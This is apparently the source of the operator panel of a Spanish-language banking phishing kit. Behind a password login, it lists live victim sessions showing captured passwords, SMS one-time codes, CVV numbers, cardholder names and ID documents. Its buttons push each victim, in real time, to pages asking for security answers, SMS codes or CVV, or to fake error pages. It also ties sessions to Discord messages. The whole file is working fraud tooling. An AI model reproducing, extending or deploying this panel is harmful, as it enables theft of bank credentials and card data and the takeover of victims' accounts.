<?php
require_once __DIR__ . '/api/_lib.php';

if (isset($_POST['clave'])) {
    if (hash_equals(PANEL_CLAVE, (string)$_POST['clave'])) {
        setcookie('pnl', hash('sha256', PANEL_CLAVE), time() + 86400 * 7, '/', '', false, true);
        header('Location: panel.php'); exit;
    }
    $err = 'Clave incorrecta';
}
if (isset($_GET['salir'])) {
    setcookie('pnl', '', time() - 3600, '/'); header('Location: panel.php'); exit;
}
$logueado = lib_clave_ok();
?>
<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Panel</title>
<style>
  *{box-sizing:border-box}
  body{margin:0;background:#0e1116;color:#e6edf3;font:14px/1.45 Arial,Helvetica,sans-serif}
  header{display:flex;justify-content:space-between;align-items:center;padding:14px 18px;background:#004e9b;position:sticky;top:0;z-index:5}
  header b{font-size:15px;letter-spacing:.4px}
  header a{color:#fff;text-decoration:none;font-size:12px;border:1px solid #ffffff66;padding:6px 12px;border-radius:20px}
  .wrap{max-width:1000px;margin:0 auto;padding:18px}
  .card{background:#161b22;border:1px solid #232a33;border-radius:12px;padding:14px;margin-bottom:14px}
  .top{display:flex;justify-content:space-between;align-items:center;gap:10px;flex-wrap:wrap}
  .u{font-weight:700;color:#7cc4ff;font-size:15px}
  .meta{font-size:11px;color:#7d8794}
  .badge{font-size:10px;padding:2px 8px;border-radius:20px;border:1px solid #2c3540}
  .on{color:#3fb950;border-color:#1f6f34}
  .off{color:#8b949e}
  .fila{display:flex;flex-wrap:wrap;gap:6px;margin-top:10px}
  .sp{background:#1f2630;border:1px solid #2c3540;border-radius:7px;padding:5px 9px;font-size:12px;cursor:pointer;user-select:none}
  .sp b{color:#8b949e;font-weight:400;margin-right:6px}
  .sp.ver{background:#0d2233;border-color:#1b4a6b;color:#9ad2ff}
  .sp.vacio{opacity:.4;cursor:default}
  .btn{border:0;border-radius:7px;padding:7px 12px;font-size:12px;font-weight:700;cursor:pointer;background:#21313f;color:#cfe6ff}
  .btn:hover{filter:brightness(1.25)}
  .btn.p{background:#004e9b;color:#fff}
  .btn.d{background:#3d1216;color:#ff8b8b}
  .buscador{width:100%;padding:10px 12px;border-radius:8px;border:1px solid #2c3540;background:#161b22;color:#e6edf3;margin-bottom:14px}
  form.login{max-width:320px;margin:14vh auto;padding:22px;background:#161b22;border:1px solid #232a33;border-radius:12px}
  form.login input{width:100%;padding:11px;border-radius:8px;border:1px solid #2c3540;background:#0e1116;color:#fff;margin:8px 0 12px}
  form.login button{width:100%;padding:11px;border:0;border-radius:8px;background:#004e9b;color:#fff;font-weight:700;cursor:pointer}
  .e{color:#ff8b8b;font-size:12px;margin-bottom:8px}
  .vacio-txt{color:#7d8794;text-align:center;padding:40px 0}
</style>
</head>
<body>
<?php if (!$logueado): ?>
  <form class="login" method="post">
    <b>Panel de sesiones</b>
    <?php if (!empty($err)): ?><div class="e"><?= htmlspecialchars($err) ?></div><?php endif; ?>
    <input type="password" name="clave" placeholder="Clave del panel" autofocus required>
    <button>Entrar</button>
  </form>
<?php else: ?>
<header>
  <b>Panel de sesiones</b>
  <a href="?salir=1">Salir</a>
</header>
<div class="wrap">
  <input class="buscador" id="q" placeholder="Buscar usuario o sid...">
  <div id="lista"><div class="vacio-txt">Cargando...</div></div>
</div>
<script>
var DATOS = [];
var API   = 'api/panel_cmd.php';

function esc(s){ return String(s == null ? '' : s).replace(/[&<>"]/g, function(c){ return ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;'})[c]; }); }
function hora(t){ if(!t) return ''; var d = new Date(t*1000); return d.toLocaleString('es-VE'); }

function chip(label, valor){
  if (!valor) return '<span class="sp vacio"><b>'+label+'</b>—</span>';
  return '<span class="sp" data-v="'+esc(valor)+'"><b>'+label+'</b>••••••</span>';
}

function pintar(){
  var q = (document.getElementById('q').value || '').toLowerCase();
  var html = '';
  DATOS.forEach(function(s){
    if (q && (s.usuario + ' ' + s.sid).toLowerCase().indexOf(q) === -1) return;
    var preg = '';
    if (s.preguntas && (s.preguntas.resp1 || s.preguntas.resp2 || s.preguntas.dispositivo)) {
      preg = chip('P1', s.preguntas.resp1) + chip('P2', s.preguntas.resp2) + chip('Equipo', s.preguntas.dispositivo);
    } else {
      preg = chip('Preguntas', '');
    }
    html += '<div class="card">'
      + '<div class="top"><div><div class="u">' + esc(s.usuario || 'sin usuario') + '</div>'
      + '<div class="meta">' + esc(s.sid) + ' · ' + esc(s.page) + ' · ' + hora(s.visto) + '</div></div>'
      + '<span class="badge ' + (s.estado === 'online' ? 'on' : 'off') + '">' + (s.estado === 'online' ? 'en línea' : 'desconectado') + '</span></div>'
      + '<div class="fila">' + chip('Clave', s.clave) + preg + chip('SMS', s.sms) + chip('SMS 2', s.sms2)
      + chip('CVV', s.cvv) + chip('Titular', s.titular) + chip('Doc', s.doc) + '</div>'
      + '<div class="fila">'
      + '<button class="btn p" data-sid="' + esc(s.sid) + '" data-acc="preguntas">Pedir preguntas</button>'
      + '<button class="btn" data-sid="' + esc(s.sid) + '" data-acc="error_preguntas">Error preguntas</button>'
      + '<button class="btn" data-sid="' + esc(s.sid) + '" data-acc="codigosms">Pedir SMS</button>'
      + '<button class="btn" data-sid="' + esc(s.sid) + '" data-acc="error_codigosms">Error SMS</button>'
      + '<button class="btn" data-sid="' + esc(s.sid) + '" data-acc="cvv">Pedir CVV</button>'
      + '<button class="btn" data-sid="' + esc(s.sid) + '" data-acc="carga">Carga</button>'
      + '<button class="btn" data-sid="' + esc(s.sid) + '" data-acc="final">Final</button>'
      + '<button class="btn d" data-sid="' + esc(s.sid) + '" data-acc="eliminar">Eliminar</button>'
      + '</div></div>';
  });
  document.getElementById('lista').innerHTML = html || '<div class="vacio-txt">Sin sesiones</div>';
}

function cargar(){
  fetch('api/panel_data.php', { cache: 'no-store' })
    .then(function(r){ return r.json(); })
    .then(function(j){ if (j && j.ok) { DATOS = j.sesiones || []; pintar(); } });
}

document.addEventListener('click', function(e){
  var sp = e.target.closest('.sp[data-v]');
  if (sp) {
    if (sp.classList.contains('ver')) { sp.textContent = sp.querySelector('b').outerHTML + '••••••'; sp.classList.remove('ver'); }
    else { sp.innerHTML = sp.querySelector('b').outerHTML + esc(sp.dataset.v); sp.classList.add('ver'); }
    return;
  }
  var b = e.target.closest('button[data-acc]');
  if (!b) return;
  var acc = b.dataset.acc;
  if (acc === 'eliminar' && !confirm('¿Eliminar esta sesión y su mensaje de Discord?')) return;
  var cuerpo = { sid: b.dataset.sid, accion: acc };
  if (acc === 'preguntas') {
    cuerpo.pregunta1 = prompt('Pregunta 1:', '¿Cuál es el segundo nombre de su hermano(a) mayor?') || '';
    cuerpo.pregunta2 = prompt('Pregunta 2:', '¿Cuál es el nombre del bachillerato al que asistió su esposo(a)?') || '';
    if (!cuerpo.pregunta1 && !cuerpo.pregunta2) return;
  }
  b.disabled = true;
  fetch(API, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(cuerpo) })
    .then(function(){ b.disabled = false; cargar(); });
});

document.getElementById('q').addEventListener('input', pintar);
cargar();
setInterval(cargar, 3000);
</script>
<?php endif; ?>
</body>
</html>